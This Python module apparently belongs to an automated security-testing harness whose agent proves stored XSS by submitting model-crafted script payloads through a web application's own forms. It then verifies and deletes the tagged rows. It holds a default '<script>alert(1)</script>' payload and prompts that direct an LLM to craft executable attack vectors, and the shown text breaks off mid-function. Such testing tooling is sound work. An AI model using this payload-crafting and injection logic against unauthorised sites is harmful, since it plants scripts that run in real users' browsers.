"""inject agent: proves "user can write content via HTTP entry" (I0–I7).

Division of labor with trigger: trigger writes directly to DB to prove sink reachability; inject only uses the app's own forms,
DB writes are performed by the app, finally using ``db_read`` / ``verify_tag`` for tri-state acceptance.
"""

from __future__ import annotations

import contextlib
import datetime as _dt
import json
import os
import re
import secrets
import string
from contextvars import ContextVar
from dataclasses import dataclass, field
from html import unescape
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, urlencode, urlsplit

from tia.ad.llm import LlmClient
from tia.cap.cleanup import (
    cleanup_new_rows,
    cleanup_tagged_rows,
    key_snapshot,
    max_key,
    parent_links,
    remove_orphan_parents,
)
from tia.cap.db_diff import write_statements
from tia.cap.delivery import Delivery, DeliveryAttempt
from tia.cap.domscan import Document, echo_snapshot, parse
from tia.cap.entry import entry_field
from tia.cap.evidence import all_rows, evidence_text, payload_rows, rows_as_dicts
from tia.cap.extra_constraints import accept_constraints
from tia.cap.forms import FormField, PageForm, forms_from_document
from tia.cap.investigate import prior_facts, run_investigation
from tia.cap.locks import TableLocks
from tia.cap.navigation import PageLocation
from tia.cap.payload_plan import chain_context
from tia.cap.placeholders import (
    PAYLOAD,
    PAYLOAD_JSON,
    count_marks,
    has_placeholder,
)
from tia.cap.placeholders import (
    fill as fill_mark,
)
from tia.cap.request_plan import PlannedRequest, plan_request
from tia.cap.requests import (
    endpoints_from_html,
    endpoints_from_source,
    extract_token,
    nonces_from,
)
from tia.cap.schema import fetch_brief, render_brief
from tia.cap.send import RequestTemplate, TemplateError, parse_template, send_request
from tia.cap.session import looks_like_login, renew_session
from tia.cap.tags import TAG_CHARS, TAG_SLOT, attach_tag, roll_tag
from tia.dom.trigger import StageRecord
from tia.inf.accounts import public_catalog
from tia.inf.reports import write_case_report
from tia.inf.runtime import get_runtime
from tia.inf.settings import attempt_limit
from tia.orch.kernel import Kernel, LocalToolClient, ToolCallError, ToolClient
from tia.orch.learning import preferred_payload_shape, record_case
from tia.schemas.envelope import ToolError
from tia.sinks.base import Observation, inject_verdict
from tia.sinks.registry import sink_class_for

DEFAULT_PAYLOAD = "<script>alert(1)</script>"

# The rows this run wrote through the application, so cleanup can always find
# them: state is set before the first POST and cleared once residue is zero.
_ACTIVE_CLEANUP: ContextVar[dict[str, Any] | None] = ContextVar(
    "tia_inject_cleanup", default=None
)


async def _cleanup_tagged_rows(kernel: Kernel, state: dict[str, Any]) -> int:
    """Delete every row this run left behind, whoever wrote it.

    The tag covers rows the application created, the insert ids the probe
    reported cover parent rows that carry no tag, and the foreign keys of the
    target table cover the parents those insert ids could not name.
    """
    case_id = str(state.get("case_id") or "")
    tag = str(state.get("tag") or "")
    links = [dict(link) for link in state.get("parents") or []]
    tables = [
        str(state.get("table") or ""),
        *[str(table or "") for table in state.get("extra_tables") or []],
        *[str(link.get("table") or "") for link in links],
    ]
    related = [
        str(row.get("table") or "") for row in state.get("extra_rows") or []
    ]
    if case_id:
        targets = get_runtime().store.write_targets(case_id)
        known = {str(target.get("table") or "") for target in targets}
        added = [
            {"table": table, "mode": "delete"}
            for table in dict.fromkeys([*tables, *related])
            if table and table not in known
        ]
        register = getattr(kernel, "set_write_targets", None)
        if added and callable(register):
            # A cleanup may have to remove a row the application created in
            # another table; register those tables for the same case.
            register(targets + added)
    for row in state.get("extra_rows") or []:
        # A parent row created by the request carries no tag of its own; it is
        # identified by the insert id the probe reported for its statement.
        table = str(row.get("table") or "")
        try:
            schema = await kernel.call("db_schema", {"table": table})
        except ToolCallError:
            continue
        found = schema.get("tables") or []
        keys = (found[0].get("primary_key") if found else []) or []
        if not keys:
            continue
        try:
            await kernel.call(
                "db_write",
                {
                    "sql": (
                        f"DELETE FROM `{table}` WHERE `{keys[0]}` = "
                        f"{int(row.get('id') or 0)}"
                    ),
                    "case_id": case_id,
                    "allow_multi": True,
                },
            )
        except ToolCallError:
            continue
    snapshots = dict(state.get("snapshots") or {})
    table = str(state.get("table") or "")
    if table in snapshots:
        # The snapshot turns the tag lookup into an indexed key range: only the
        # rows created after the request are examined at all.
        tags = [str(item) for item in state.get("tags") or [] if str(item)]
        residue = 0
        for one in tags or ([tag] if tag else []):
            residue += await cleanup_new_rows(
                kernel, case_id=case_id, snapshots=snapshots, tag=one
            )
    else:
        columns = [str(column) for column in state.get("columns") or [] if str(column)]
        if not columns and state.get("column"):
            columns = [str(state["column"])]
        tags = [str(item) for item in state.get("tags") or [] if str(item)]
        residue = 0
        for one in tags or ([tag] if tag else []):
            residue += await cleanup_tagged_rows(
                kernel,
                case_id=case_id,
                table=table,
                columns=columns,
                tag=one,
            )
    snapshot = {
        str(table): int(value)
        for table, value in (state.get("parent_max") or {}).items()
    }
    await remove_orphan_parents(
        kernel, case_id=case_id, links=links, snapshot=snapshot
    )
    return residue

#: Verification attempts on the read page: bounded exploration, not one shot.
VERIFY_ATTEMPTS = attempt_limit("verify", 4)
WRITE_ATTEMPTS = attempt_limit("write", 3)
_TAG_RE = re.compile(r"<tia-([a-z0-9]{4})>")
_POST_VAR_RE = re.compile(r"\$_POST\[\s*[\'\"]([A-Za-z_][\w]*)[\'\"]\s*\]")


@dataclass
class InjectResult:
    case_id: str
    verdict: str
    stages: list[StageRecord] = field(default_factory=list)
    notes: dict[str, Any] = field(default_factory=dict)
    residue: int = 0
    report: str = ""
    trace: list[Any] = field(default_factory=list)


@dataclass
class _Form:
    action: str
    method: str
    fields: dict[str, str]
    files: list[str] = field(default_factory=list)
    types: dict[str, str] = field(default_factory=dict)


def _default_field_value(name: str, kind: str, value: str) -> str:
    """A value the page is likely to accept when the planner leaves a field empty.

    Mirrors what a browser would do with a form the user only partly fills: the
    field's own type decides a plausible value instead of one constant string.
    """
    if value:
        return value
    lowered = (kind or "text").lower()
    if lowered in {"hidden", "submit", "button", "image", "reset"}:
        return value or "1"
    if lowered in {"number", "range"}:
        return "1"
    if lowered == "email":
        return "tia@example.test"
    if lowered == "url":
        return "http://localhost/"
    if lowered == "tel":
        return "10000000000"
    if lowered == "date":
        return "2020-01-01"
    if lowered == "checkbox":
        return "on"
    if lowered == "radio":
        return "on"
    if lowered == "password":
        return "tia-dev-pass"
    if lowered in {"file"}:
        return ""
    if name.lower() in {"quantity", "qty", "amount", "price"}:
        return "1"
    return "tia"


def _tag() -> str:
    """4-char lowercase alphanumeric: serves as evidence and passes common length limits."""
    alphabet = string.ascii_lowercase + string.digits
    return "".join(secrets.choice(alphabet) for _ in range(4))


def _walk(document: Document) -> list[Any]:
    return list(document.nodes)


def _forms(document: Document, page_url: str) -> list[_Form]:
    """Page forms via the shared parser, preserving the inject agent's dict view."""
    return [
        _Form(
            action=form.action,
            method=form.method,
            fields={field.name: field.value for field in form.fields},
            files=list(form.files),
            types={field.name: field.type for field in form.fields},
        )
        for form in forms_from_document(document, page_url)
    ]


_INSERT_RE = re.compile(
    r"insert\s+(?:ignore\s+)?into\s+([`\"]?)([A-Za-z_][\w]*)\1\s*\(([^)]*)\)", re.I
)


def _insert_line(lines: list[dict[str, Any]]) -> int | None:
    """Absolute line number of the INSERT statement inside a source window."""
    for item in lines:
        if _INSERT_RE.search(str(item.get("text", ""))):
            number = item.get("n")
            if isinstance(number, int):
                return number
    return None


_INSERT_TABLE_RE = re.compile(
    r"INSERT\s+INTO\s+[`'\"]?([A-Za-z_][\w]*)", re.IGNORECASE
)


def _insert_tables(lines: list[dict[str, Any]], limit: int = 4) -> list[str]:
    """Tables the source window inserts into (a request may write several)."""
    found: list[str] = []
    for item in lines:
        for name in _INSERT_TABLE_RE.findall(str(item.get("text", ""))):
            if name not in found:
                found.append(name)
        if len(found) >= limit:
            break
    return found


def _insert_lines(lines: list[dict[str, Any]], limit: int = 4) -> list[int]:
    """Every INSERT statement line in the window (a request may write several tables)."""
    found: list[int] = []
    for item in lines:
        if _INSERT_RE.search(str(item.get("text", ""))):
            number = item.get("n")
            if isinstance(number, int) and number not in found:
                found.append(number)
        if len(found) >= limit:
            break
    return found


def _infer_target(source_text: str, sink_code: str, params: list[str]) -> dict[str, Any] | None:
    """Infer INSERT target table and columns from source; return None if unavailable."""
    insert = _INSERT_RE.search(source_text)
    if insert is None:
        return None
    table = insert.group(2)
    columns = [c.strip().strip("`\"") for c in insert.group(3).split(",") if c.strip()]
    bind = re.search(r'bind(?:Param|Value)\(\s*[\'"]:([A-Za-z_][\w]*)[\'"]', sink_code)
    column = bind.group(1) if bind else (params[0] if params else columns[-1] if columns else "")
    if column not in columns:
        # If colon name and column name do not match exactly, retry by parameter name
        candidate = params[0] if params and params[0] in columns else ""
        column = candidate or (columns[0] if columns else "")
    return {"table": table, "columns": columns, "column": column}


def _best_pair_hint(pair_hints: list[dict[str, Any]] | None) -> dict[str, Any] | None:
    """Highest-confidence read/write hint that names a table."""
    for hint in pair_hints or []:
        if hint.get("table"):
            return hint
    return None


def _column_type(table: dict[str, Any], column: str) -> str:
    for item in table.get("columns") or []:
        if str(item.get("name")) == column:
            return str(item.get("type") or "")
    return ""


async def _probe_state(
    kernel: Kernel, case_id: str, target: dict[str, Any], notes: dict[str, Any]
) -> Any:
    """Ask the state probe what values a legal INSERT into the target needs."""
    from tia.dom.state_probe import StateProbeRequest, constant_review, run_state_probe

    table = str(target.get("table") or "")
    if not table:
        return None
    request = StateProbeRequest(
        case_id=case_id,
        table=table,
        payload_columns=[str(c) for c in target.get("columns") or [] if str(c)],
        register_targets=kernel.set_write_targets,
        review=constant_review(),
    )
    try:
        plan = await run_state_probe(kernel.call, request)
    except ToolCallError as exc:
        notes["state_probe_error"] = f"{exc.code.value}: {exc.message}"
        return None
    notes["state_plan"] = plan.to_dict()
    try:
        from tia.inf.runtime import get_runtime

        get_runtime().store.save_state_plan(case_id, plan.to_dict())
    except Exception:  # noqa: BLE001 - persistence must not break the run
        pass
    return plan if plan.status == "READY" else None


def _merge_chain_columns(target: dict[str, Any], steps: list[dict[str, Any]]) -> None:
    """Cleanup must sweep every column a chain hop writes, not only the sink column."""
    columns = [str(column) for column in target.get("columns") or []]
    for step in steps:
        for column in step.get("columns") or ([step.get("column")] if step.get("column") else []):
            text = str(column or "")
            if text:
                columns.append(text)
    target["columns"] = list(dict.fromkeys(columns))


async def _count_tagged_rows(kernel: Any, table: str, tag: str, *, max_columns: int = 8) -> int:
    """Count rows of ``table`` whose text columns already carry the tag.

    The application, not the agent, decides which statement and which columns a
    form writes; this looks at the stored data instead of the statement.
    """

    schema = await kernel.call("db_schema", {"table": table})
    tables = schema.get("tables") or []
    if not tables:
        return 0
    columns = [
        str(item.get("name"))
        for item in tables[0].get("columns") or []
        if "char" in _column_type(tables[0], str(item.get("name")))
        or "text" in _column_type(tables[0], str(item.get("name")))
    ][:max_columns]
    if not columns:
        return 0
    where = " OR ".join(f"`{name}` LIKE '%{tag}%'" for name in columns)
    found = await kernel.call("db_read", {"sql": f"SELECT COUNT(*) AS n FROM `{table}` WHERE {where}"})
    rows = found.get("rows") or []
    try:
        return int((rows[0] or {}).get("n") or 0)
    except (TypeError, ValueError):
        return 0


def _tag_in_sent_request(notes: dict[str, Any], tag: str) -> bool:
    """True when the request that executed the write point carried the tag."""

    if not tag:
        return False
    probe = notes.get("i5_write_probe") or {}
    if not probe.get("executed"):
        return False
    sent = notes.get("request_sent") or {}
    blob = json.dumps(sent, ensure_ascii=False, default=str)
    return tag in blob


def _tag_in_write_evidence(notes: dict[str, Any], tag: str) -> bool:
    """Report whether the write-point probe saw the tag in the statement it ran."""

    if not tag:
        return False
    probe = notes.get("i5_write_probe") or {}
    for item in probe.get("tag_rows") or []:
        if tag in json.dumps(item, ensure_ascii=False, default=str):
            return True
    for query in probe.get("queries") or []:
        if tag in json.dumps(query, ensure_ascii=False, default=str):
            return True
    for item in notes.get("payload_write_sql") or []:
        if tag in json.dumps(item, ensure_ascii=False, default=str):
            return True
    return False


def _stage_trace(
    notes: dict[str, Any],
    stage: str,
    note: str,
    verdict: str = "",
    reason: str = "",
) -> None:
    """Record one state-machine step so a run can be replayed from its log."""
    item = {"stage": stage, "note": note}
    if verdict:
        item["verdict"] = verdict
    if reason:
        item["reason"] = reason
    notes.setdefault("stage_trace", []).append(item)
    arrow = f" -> {verdict}" if verdict else ""
    detail = f" ({reason})" if reason else ""
    print(f"[stage] {stage}{arrow}{detail}: {note}", flush=True)


async def _stage_i0_baseline(
    *,
    kernel: Kernel,
    base_url: str,
    tag: str,
    raw_slice: dict[str, Any],
    sink: str,
    sink_file: str,
    sink_line: int,
    stages: list[StageRecord],
) -> tuple[str, str]:
    """I0 Baseline: open the case and assert the page has no tag yet.

    Returns ``(case_id, failed_verdict)``; the verdict is empty when the baseline
    is clean.  A dirty baseline is a fact, not a retry.
    """

    def stage(name: str, ok: bool, note: str) -> None:
        stages.append(StageRecord(stage=name, ok=ok, note=note))

    async def call(
        tool: str, arguments: dict[str, Any], **kwargs: Any
    ) -> dict[str, Any]:
        data = await kernel.call(tool, arguments, **kwargs)
        return data if isinstance(data, dict) else {}

    try:
        case = await call(
            "case_open",
            {
                "agent": "inject",
                "slice": {"sink": f"{sink_file}:{sink_line}  {sink}", "kind": raw_slice.get("kind", "SQL")},
                "write_targets": [],
            },
        )
    except ToolCallError as exc:
        stage("I0", False, f"case_open failed: {exc}")
        return "", "ENV_ERROR"
    case_id = str(case.get("case_id", ""))
    kernel.case_id = case_id
    baseline = await call("verify_tag", {"url": base_url, "tag": tag})
    if baseline.get("found"):
        stage("I0", False, "BASELINE_DIRTY: tag already exists on page")
        return case_id, "BASELINE_DIRTY"
    stage("I0", True, f"baseline clean tag={tag}")
    return case_id, ""


async def _stage_i7_cleanup(
    *,
    kernel: Kernel,
    state: dict[str, Any],
    result: InjectResult,
    cleanup: bool,
    tag: str,
    column: str,
    stages: list[StageRecord],
    notes: dict[str, Any],
) -> None:
    """I7 Cleanup: remove the rows this case generated and report the residue."""
    state["column"] = column
    if cleanup and state.get("pending"):
        result.residue = await _cleanup_tagged_rows(kernel, state)
        state["pending"] = result.residue != 0
        notes["cleanup"] = {
            "residue": result.residue,
            "tag": tag,
            "table": str(state.get("table") or ""),
            "tags": [str(item) for item in state.get("tags") or []],
            "attempt_tags": [str(item) for item in notes.get("attempt_tags") or []],
        }
        stages.append(
            StageRecord(
                stage="I7",
                ok=result.residue == 0,
                note=(
                    f"cleanup table={state.get('table') or '?'} "
                    f"tags={len(state.get('tags') or [])} residue={result.residue}"
                ),
            )
        )
    else:
        stages.append(StageRecord(stage="I7", ok=True, note="no data to clean"))


async def _stage_i1_write_path(
    *,
    kernel: Kernel,
    raw_slice: dict[str, Any],
    sink: str,
    sink_file: str,
    sink_line: int,
    params: list[str],
    pair_hints: list[dict[str, Any]],
    stages: list[StageRecord],
    notes: dict[str, Any],
    known: dict[str, Any] | None = None,
) -> tuple[dict[str, Any] | None, list[str], str, str, dict[str, Any]]:
    """I1 Write path symbolic: find the INSERT target of the write path.

    Returns ``(target, params, failed_verdict)``; the verdict is empty when the
    write path was found.
    """

    def stage(name: str, ok: bool, note: str) -> None:
        stages.append(StageRecord(stage=name, ok=ok, note=note))

    try:
        source = await kernel.call(
            "source_read",
            {"file": sink_file, "line_from": max(1, sink_line - 40), "line_to": sink_line + 10},
        )
    except ToolCallError as exc:
        stage("I1", False, f"source_read failed: {exc}")
        return None, params, "PATH_UNREACHABLE", "", {}
    source = source if isinstance(source, dict) else {}
    text = "\n".join(str(item.get("text", "")) for item in source.get("lines") or [])
    if not params:
        # The trigger slice carries no source parameters; recover POST fields from the write path itself.
        params = sorted(set(_POST_VAR_RE.findall(text)))
        notes["params_from_source"] = params
    target: dict[str, Any] | None = (
        {
            "table": str(known.get("table") or ""),
            "columns": [str(known.get("column") or "")],
            "column": str(known.get("column") or ""),
            "source": "constraint",
        }
        if known and known.get("table") and known.get("column")
        else _infer_target(text, str(raw_slice.get("sinkCode") or sink), params)
    )
    if target is None and known and known.get("table"):
        target = {
            "table": str(known.get("table")),
            "columns": [str(known.get("column") or "")],
            "column": str(known.get("column") or ""),
            "source": "constraint",
        }
    hint = _best_pair_hint(pair_hints)
    inferred_table = str((target or {}).get("table") or "")
    if hint is not None:
        # The pairing prior names the storage the read path renders; the write
        # path only has to be a form the application accepts. Prefer the read
        # side's table/columns over whatever INSERT the source window shows first.
        hint_columns = [str(item) for item in hint.get("columns") or []]
        column = hint_columns[0] if hint_columns else str((target or {}).get("column") or "")
        target = {
            "table": str(hint["table"]),
            "columns": hint_columns or ([column] if column else []),
            "column": column,
            "source": "pair_hint",
        }
        notes["pair"] = {
            "pair_id": hint.get("pair_id"),
            "confidence": hint.get("confidence"),
            "side": hint.get("side"),
            "table": hint.get("table"),
            "columns": hint_columns,
        }
    if target is None:
        stage("I1", False, "INSERT target table not found")
        return None, params, "WRITE_NOT_REACHED", "", {}
    notes["target"] = target
    insert_line: int | None = None
    if hint is None or inferred_table == str(target["table"]):
        insert_line = _insert_line([item for item in source.get("lines") or [] if isinstance(item, dict)])
        if insert_line is not None:
            target["line"] = insert_line
    kernel.set_write_targets([{"table": target["table"], "column": target["column"], "mode": "delete"}])
    stage(
        "I1",
        True,
        f"target={target['table']}.{target['column']} columns={target['columns']} line={insert_line}",
    )
    return target, params, "", text, source




async def _stage_i3_payload(
    *,
    kernel: Kernel,
    target: dict[str, Any],
    payload_base: str,
    tag: str,
    payload_constraints: dict[str, Any] | None,
    raw_slice: dict[str, Any],
    learning: Any,
    feedback: str,
    shape_hint: str,
    text: str,
    notes: dict[str, Any],
    stages: list[StageRecord],
) -> tuple[str, dict[str, int | None], dict[str, str], Any, dict[str, Any]]:
    """I3 Length budget: shape the payload for the column it will be written to."""

    def stage(name: str, ok: bool, note: str) -> None:
        stages.append(StageRecord(stage=name, ok=ok, note=note))

    async def call(
        tool: str, arguments: dict[str, Any], **kwargs: Any
    ) -> dict[str, Any]:
        data = await kernel.call(tool, arguments, **kwargs)
        return data if isinstance(data, dict) else {}

    # ---- I3 Length budget: pick the widest writable column that fits the payload ----
    schema = await call("db_schema", {"table": target["table"]})
    widths: dict[str, int | None] = {}
    column_limits: dict[str, str] = {}
    for table_item in schema.get("tables") or []:
        if table_item.get("name") == target["table"]:
            for column in table_item.get("columns") or []:
                widths[str(column.get("name"))] = column.get("length")
                column_limits[str(column.get("name"))] = (
                    f"{column.get('type') or 'text'}({column.get('length') or '?'})"
                )
    constraints = dict(payload_constraints or {})
    sink_class = sink_class_for(str(raw_slice.get("kind") or "Xss"))
    learned_shape = preferred_payload_shape(learning, constraints.get("context_kind"))
    budget_value = constraints.get("max_length") if constraints else None
    accepted_payloads: list[tuple[str, str]] = []

    def _accept_payload(reply: dict[str, Any]) -> tuple[bool, str]:
        candidate = str(reply.get("payload") or "")
        if not candidate:
            return False, "payload must not be empty"
        if TAG_SLOT in candidate:
            return False, (
                "payload must not contain a tag; the framework appends its own "
                "identity tag after the value, so write the attack vector only"
            )
        if isinstance(budget_value, int) and len(candidate) + TAG_CHARS > budget_value:
            return False, (
                f"payload is {len(candidate)} chars and the column accepts at "
                f"most {budget_value}; the framework also appends a 5-char tag"
            )
        accepted_payloads.append((candidate, str(reply.get("why") or "")))
        return True, ""

    context = [
        f"target column: {target.get('table')}.{target.get('column')} "
        f"({column_limits.get(str(target.get('column') or ''), '?')})",
        f"context the output sits in: {constraints.get('context_kind') or notes.get('context_kind') or 'unknown'}",
        f"column length budget: {budget_value if budget_value is not None else 'unknown'}",
        f"shape the site's learning suggests: {learned_shape or '(none)'}",
        "sink source:" + chr(10) + str(notes.get("read_sink_code") or text or ""),
    ]
    if feedback:
        context.append("what failed last time on the read page:" + chr(10) + feedback)
    markup = chain_context(notes)
    if markup:
        context.append("markup around the rendered value:" + chr(10) + markup)
    await run_investigation(
        LlmClient.from_env(),
        call,
        agent="inject",
        stage="I3 rebuild payload" if feedback else "I3 payload",
        task=(
            "Craft the attack vector that will be stored in the target column "
            "and executed by the read page. It must run script in a browser: "
            "any mechanism is fine (an element with an event handler, a script "
            "block, a javascript: url, template syntax that the app evaluates). "
            "Do not assume a particular function is allowed to run; execution "
            "is what the harness detects, not a dialog. Do not add any tag or "
            "placeholder: the request shape already marks where the value goes. "
            "Stay within the column length budget. Read the sink "
            "and its filters before answering."
        ),
        context=chr(10).join(context),
        tools=[
            "source_read",
            "source_grep",
            "context_classify",
            "filter_analyze",
            "db_schema",
            "trace_run",
        ],
        submit_schema=(
            '{"payload": "<executable attack vector>", '
            '"why": "<what in the sink proves it executes>"}'
        ),
        validate=_accept_payload,
        notes=notes,
        prior=prior_facts(notes, db=True),
    )
    if not accepted_payloads:
        stage("I3", False, "no payload was crafted for this column")
        return "", widths, column_limits, sink_class, constraints
    # The payload holds no tag: the delivery step rolls one tag for this one
    # request and appends it to this value, so the value written and the value
    # I6 looks for are the same.
    payload = str(accepted_payloads[-1][0])
    notes["payload_from_model"] = True
    notes["payload_model_reason"] = accepted_payloads[-1][1]
    stage("I3", True, "payload crafted by the model")
    if feedback:
        notes["feedback"] = feedback
    if constraints:
        notes["payload_constraints"] = constraints
    return payload, widths, column_limits, sink_class, constraints


async def _stage_i4_intersect(
    *,
    kernel: Kernel,
    target: dict[str, Any],
    tag: str,
    candidates: list[str],
    column_params: dict[str, str],
    widths: dict[str, int | None],
    payload: str,
    forms: list[_Form],
    source: dict[str, Any],
    notes: dict[str, Any],
    result: InjectResult,
    stages: list[StageRecord],
) -> dict[str, Any] | None:
    """I4 Intersect: pick the field whose column fits, then lock the write set."""

    def stage(name: str, ok: bool, note: str) -> None:
        stages.append(StageRecord(stage=name, ok=ok, note=note))

    template_raw = notes.get("request_template")
    if isinstance(template_raw, dict) and notes.get("entry_fallback") != "endpoint":
        merged = {
            str(k): str(v)
            for k, v in {
                **(template_raw.get("query") or {}),
                **(template_raw.get("params") or {}),
            }.items()
        }
        holder = next(
            (k for k, v in merged.items() if has_placeholder(v)),
            "",
        )
        if holder:
            merged[holder] = fill_mark(merged[holder], payload)[0]
            forms = [
                _Form(
                    action=str(template_raw.get("url") or ""),
                    method=str(template_raw.get("method") or "POST"),
                    fields=merged,
                    types={},
                )
            ]
            candidates = [holder]
            notes["entry_template"] = {
                "url": str(template_raw.get("url") or ""),
                "method": str(template_raw.get("method") or "POST"),
                "field": holder,
                "account": str(template_raw.get("account") or ""),
            }
    fitting: list[tuple[int, str, str]] = []
    carrier = str(notes.get("payload_carrier") or "")
    param_columns = {parameter: column for column, parameter in column_params.items()}
    if carrier and carrier in candidates:
        candidates = [carrier] + [item for item in candidates if item != carrier]
    for candidate in candidates:
        column = param_columns.get(candidate) or (
            candidate if candidate in target["columns"] else target["column"]
        )
        width = widths.get(column)
        if width is None or len(payload) <= int(width):
            fitting.append((int(width or 0), candidate, column))
    if not fitting:
        stage("I3", False, f"payload {len(payload)} exceeds every candidate column: {widths}")
        result.verdict = "LENGTH_EXCEEDED"
        return None
    _, field_name, chosen_column = max(fitting)
    form = next(f for f in forms if field_name in f.fields)
    target["column"] = chosen_column
    notes["entry"] = {"url": form.action, "method": form.method, "field": field_name, "fields": form.fields}
    notes["payload"] = payload
    links = parent_links(str(target.get("table") or ""))
    parent_max = {
        str(link["table"]): await max_key(kernel, str(link["table"]), str(link["parent_column"]))
        for link in links
    }
    write_tables = [str(target.get("table") or "")]
    write_tables += [str(link.get("table") or "") for link in links]
    write_tables += _insert_tables(
        [item for item in source.get("lines") or [] if isinstance(item, dict)]
    )
    snapshots = await key_snapshot(kernel, write_tables)
    state: dict[str, Any] = {
        "kernel": kernel,
        "case_id": result.case_id,
        "form": form,
        "field_name": field_name,
        "table": str(target.get("table") or ""),
        "column": chosen_column,
        "tag": tag,
        "pending": False,
        "parents": links,
        "parent_max": parent_max,
        "snapshots": snapshots,
    }
    _ACTIVE_CLEANUP.set(state)
    # One writer/verifier per table; released when I7 (or the guard) finishes.
    try:
        locks = TableLocks(
            get_runtime().store,
            owner=result.case_id,
            tables=[str(item) for item in write_tables if item],
        )
        await locks.acquire()
        state["locks"] = locks
    except ToolError as exc:
        notes["lock_error"] = f"{exc.code.value}: {exc.message}"
        state["locks"] = None
    notes["_cleanup_needed"] = True
    stage("I4", True, f"intersect: field={field_name}, column={chosen_column}, payload {len(payload)} chars")


    return state


async def _stage_i2_entry(
    *,
    kernel: Kernel,
    base_url: str,
    sink: str,
    sink_file: str,
    sink_line: int,
    raw_slice: dict[str, Any],
    text: str,
    params: list[str],
    verify_url: str | None,
    notes: dict[str, Any],
    stages: list[StageRecord],
    feedback: str = "",
    prior: str | None = None,
    constraint_task: str = "",
) -> tuple[list[_Form], list[str], dict[str, str], str, str]:
    """I2 Entry reconstruction: locate the write page, then read its form.

    Returns (forms, candidates, column_params, page_url, failed_verdict);
    the verdict is empty when an entry was found.
    """

    def stage(name: str, ok: bool, note: str) -> None:
        stages.append(StageRecord(stage=name, ok=ok, note=note))

    async def call(
        tool: str, arguments: dict[str, Any], **kwargs: Any
    ) -> dict[str, Any]:
        data = await kernel.call(tool, arguments, **kwargs)
        return data if isinstance(data, dict) else {}

    # ---- I2 Entry reconstruction: locate the page, then read its form ----
    site_root = base_url
    accounts = public_catalog(get_runtime().settings.accounts_path)
    accepted: list[PageLocation] = []
    model = LlmClient.from_env()
    if model is None:
        stage("I2", False, "no model configured for I2")
        return [], [], {}, base_url, "ENV_ERROR"

    async def _investigate_call(
        tool: str, arguments: dict[str, Any], **kwargs: Any
    ) -> dict[str, Any]:
        data = await call(tool, arguments, **kwargs)
        return data if isinstance(data, dict) else {}

    templates: list[dict[str, Any]] = []

    def _accept_write_page(reply: dict[str, Any]) -> tuple[bool, str]:
        method = str(reply.get("method") or "GET").upper()
        if method not in ("GET", "POST"):
            return False, "method must be GET or POST"
        url = str(reply.get("url") or "")
        base = urlsplit(site_root)
        split_url = urlsplit(url)
        if (
            split_url.scheme not in ("http", "https")
            or not split_url.netloc
            or (split_url.scheme, split_url.netloc) != (base.scheme, base.netloc)
        ):
            return False, "url must be an absolute http(s) address on the target origin"
        query: dict[str, str] = {}
        post: dict[str, str] = {}
        for name, bucket in (("query", query), ("params", post)):
            raw = reply.get(name)
            if raw is None:
                continue
            if not isinstance(raw, dict):
                return False, f"{name} must be an object of name: value"
            for key, value in raw.items():
                if isinstance(value, (dict, list)):
                    return False, f"{name} values must be scalars"
                bucket[str(key)] = str(value)
        placeholders = sum(
            count_marks(value) for value in [*query.values(), *post.values()]
        )
        if constraint_task:
            if placeholders:
                return False, (
                    "this request must carry the concrete values the action "
                    "needs; every value must be final"
                )
            if not (query or post):
                return False, "name the values that make the condition true"
        else:
            if placeholders > 1:
                return False, (
                    "put exactly one payload placeholder in one value "
                    "(" + PAYLOAD + " or " + PAYLOAD_JSON + ")"
                )
            if placeholders == 0:
                return False, (
                    "decide which single value carries the payload and mark it "
                    "with exactly one placeholder: " + PAYLOAD + " inserts the "
                    "payload as it is, " + PAYLOAD_JSON + " inserts it escaped for "
                    "a JSON string"
                )
        account = str(reply.get("account") or "")
        labels = {str(item.get("label") or "") for item in accounts}
        if account and account not in labels:
            return False, "account must be one of: " + ", ".join(sorted(labels))
        templates.append(
            {
                "method": method,
                "url": url,
                "query": query,
                "params": post,
                "account": account,
                "why": str(reply.get("why") or ""),
            }
        )
        return True, ""

    nodes = [
        f"{str(node.get('file') or '')}:{int(node.get('line') or 0)}"
        for node in raw_slice.get("nodes") or []
        if isinstance(node, dict) and node.get("file")
    ]
    context_parts = [
        f"site root: {site_root}",
        f"sink writes {sink} at {sink_file}:{sink_line}",
        f"slice params: {', '.join(params) or '(none)'}",
        f"slice nodes: {', '.join(nodes) or '(none)'}",
    ]
    if verify_url:
        context_parts.append(f"page that links to the write handler: {verify_url}")
    if accounts:
        context_parts.append(
            "accounts: "
            + ", ".join(
                f"{item['label']}({','.join(item.get('roles') or [])})"
                for item in accounts
            )
        )
    if feedback:
        context_parts.append("previous attempt failed:" + chr(10) + feedback)
    context_parts.append("source around the sink:" + chr(10) + text)
    await run_investigation(
        model,
        _investigate_call,
        agent="inject",
        stage="I2 locate write page",
        task=(
            (
                "Name the request that performs this action through the page: "
                + constraint_task
                + ". The write point it must reach is "
                + f"{sink_file}:{sink_line}: name the page whose submission runs "
                "exactly that statement, not another handler that writes a similar "
                "table. Put every value the request needs in query or params: "
                "query holds the parameters the URL carries (routing, action "
                "names), params holds the values the form posts. Never mix the two "
                "objects."
            )
            if constraint_task
            else (
                "Find the page a real user fills in and submits so this sink "
                "stores data, and name it with the HTTP method and the parameters "
                "needed to open that page. The write point this slice reaches is "
                f"{sink_file}:{sink_line}: locate the page whose submission runs "
                "exactly that statement, not another handler that writes a similar "
                "table. Put values the URL carries (routing, action names) in "
                "query, and values the form posts in params. Never mix the two "
                "objects. Put exactly one payload placeholder in exactly one "
                "value: the field this slice writes. " + PAYLOAD + " inserts the "
                "payload as it is. " + PAYLOAD_JSON + " inserts the payload "
                "escaped so it survives inside a JSON string: use it when the "
                "server parses that value as JSON, for example params: {<json "
                "field>: '{\"text\": \"" + PAYLOAD_JSON + "\"}'}. Do not put the "
                "payload, a probe value or a tag anywhere else; the other values "
                "only navigate. If the page has no form, still name the request a "
                "browser would make when it is submitted. Example shape: {method: "
                "POST, url: <absolute page url>, query: {<GET parameter>: <value>}, "
                "params: {<POST form field>: <value>, <field that carries the "
                "value>: " + PAYLOAD + "}, account: <label or empty>, why: <source "
                "evidence>}."
            )
        ),
        context=chr(10).join(context_parts),
        tools=[
            "source_read",
            "source_grep",
            "includer_trace",
            "endpoint_search",
            "form_parse",
            "flow_lookup",
            "http_request",
        ],
        submit_schema=(
            '{"method": "GET|POST", "url": "<absolute page url>", '
            '"query": {"<GET parameter>": "<value>"}, '
            '"params": {"<POST parameter>": "<value>"}, '
            '"account": "<label or empty>", '
            '"why": "<what in the source proves it>"}'
        ),
